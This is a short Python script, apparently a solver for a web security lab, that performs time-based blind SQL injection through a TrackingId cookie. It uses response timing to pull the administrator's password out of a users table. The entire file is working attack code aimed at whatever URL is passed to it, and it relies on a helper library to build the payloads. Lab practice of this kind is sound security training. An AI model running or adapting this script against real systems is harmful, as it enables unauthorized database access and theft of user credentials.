#!/usr/bin/env python3
from time import perf_counter

from lib.sqli import blind
from lib.client import Target

EXPR = "SELECT password FROM users WHERE username='administrator'"
DELAY = 5
THRESHOLD = 2.5


def make_oracle(target: Target, tracking_id: str) -> blind.Oracle:
    def oracle(dialect, condition: str) -> bool:
        payload = blind.time_payload(tracking_id, condition, dialect, DELAY)
        start = perf_counter()
        target.get("/", inject={"TrackingId": payload})
        return perf_counter() - start >= THRESHOLD
    return oracle


def main() -> None:
    args = blind.arg_parser().parse_args()
    with Target.from_url(args.url, session=args.session, timeout=DELAY + 10) as target:
        blind.solve(target, args, make_oracle, EXPR)


if __name__ == "__main__":
    main()
